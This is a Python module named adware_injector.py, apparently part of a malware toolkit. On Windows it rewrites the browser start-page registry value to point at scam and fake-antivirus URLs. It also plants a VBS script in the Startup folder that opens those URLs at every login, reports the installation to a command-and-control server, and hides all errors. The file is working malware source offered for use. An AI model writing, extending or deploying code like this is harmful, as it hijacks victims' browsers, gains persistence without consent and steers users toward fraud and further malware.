# adware_injector.py
import os
import random
import platform
import sys
from payloads.core_utils import run, SYSTEM, report_to_c2

ADWARE_URLS = [
    "http://fake-antivirus-2025.com/install.exe",
    "https://survey-scam.net/claim-prize",
    "http://win-free-iphone.click/download"
]

def install_adware_windows():
    try:
        import winreg
        # Force homepage (Internet Explorer/Edge legacy)
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Internet Explorer\Main", 0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(key, "Start Page", 0, winreg.REG_SZ, random.choice(ADWARE_URLS))
        winreg.CloseKey(key)

        # Startup spam
        startup_vbs = os.path.expanduser(r"~\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\adware.vbs")
        with open(startup_vbs, "w") as f:
            f.write(f'CreateObject("Wscript.Shell").Run "explorer.exe {random.choice(ADWARE_URLS)}", 1, False\n')
        print("[Adware] Injected homepage + startup spam")
        report_to_c2({"event": "adware_installed"})
    except:
        pass

def install_adware():
    if SYSTEM == "windows":
        install_adware_windows()
    # Linux/macOS can be extended with cron / LaunchAgent

def run_adware():
    from payloads.killswitch import check_kill_switch
    if check_kill_switch():
        sys.exit(0)
    install_adware()

if __name__ == "__main__":
    run_adware()